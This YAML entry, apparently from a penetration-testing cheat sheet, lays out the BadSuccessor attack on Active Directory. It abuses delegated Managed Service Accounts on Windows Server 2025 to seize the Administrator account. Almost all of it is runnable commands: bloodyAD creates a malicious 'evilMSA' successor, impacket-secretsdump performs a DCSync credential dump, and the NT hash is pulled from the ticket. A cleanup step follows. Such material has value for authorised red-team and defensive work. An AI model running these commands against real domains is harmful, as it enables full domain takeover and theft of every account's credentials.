---
description: |
  BadSuccessor — abuse delegated Managed Service Accounts (dMSA) on Windows Server 2025 to take over any AD account including Domain Admin. Requires CreateChild right on an OU. The resulting dMSA TGT contains the target account's NT hash under "previous keys".
commands:
  - have: Credentials
    cmd: |
      # Check if domain is vulnerable (requires DFL 2025 + at least one Server 2025 DC)
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 msldap badsuccessor_check

      # Create a dMSA set as successor to target account (default target: Administrator)
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 add badSuccessor evilMSA -t 'CN=Administrator,CN=Users,DC=senshu,DC=local' --ou 'CN=Computers,DC=senshu,DC=local'

      # For DCs older than build 26100.4946 — skips writing msDS-Superseded* on the target
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 add badSuccessor evilMSA -t 'CN=Administrator,CN=Users,DC=senshu,DC=local' --ou 'CN=Computers,DC=senshu,DC=local' --prepatch

      # Authenticate as the dMSA — TGT ccache is written automatically
      # Authenticate as evilMSA — TGT contains Administrator's NT hash in the "previous keys" field
      export KRB5CCNAME=evilMSA.ccache
      # Option 1: DCSync directly (evilMSA inherits Administrator's privileges)
      impacket-secretsdump senshu.local/'evilMSA$'@DC01.senshu.local -k -no-pass
      # Option 2: inspect TGT to extract the NT hash from previous keys
      impacket-describeTicket evilMSA.ccache | grep -i 'previous\|key'

      # Cleanup
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 remove object evilMSA
phase:
  - Exploitation
target_os:
  - Windows
services:
  - Active_Directory
  - Kerberos
  - LDAP
techniques:
  - CVE_Exploit
  - Delegation_Abuse
references:
  - https://github.com/CravateRouge/bloodyAD
  - https://seriotonctf.github.io/BloodyAD-Cheatsheet/
  - https://github.com/fortra/impacket
  - https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory
  - https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-29810
---
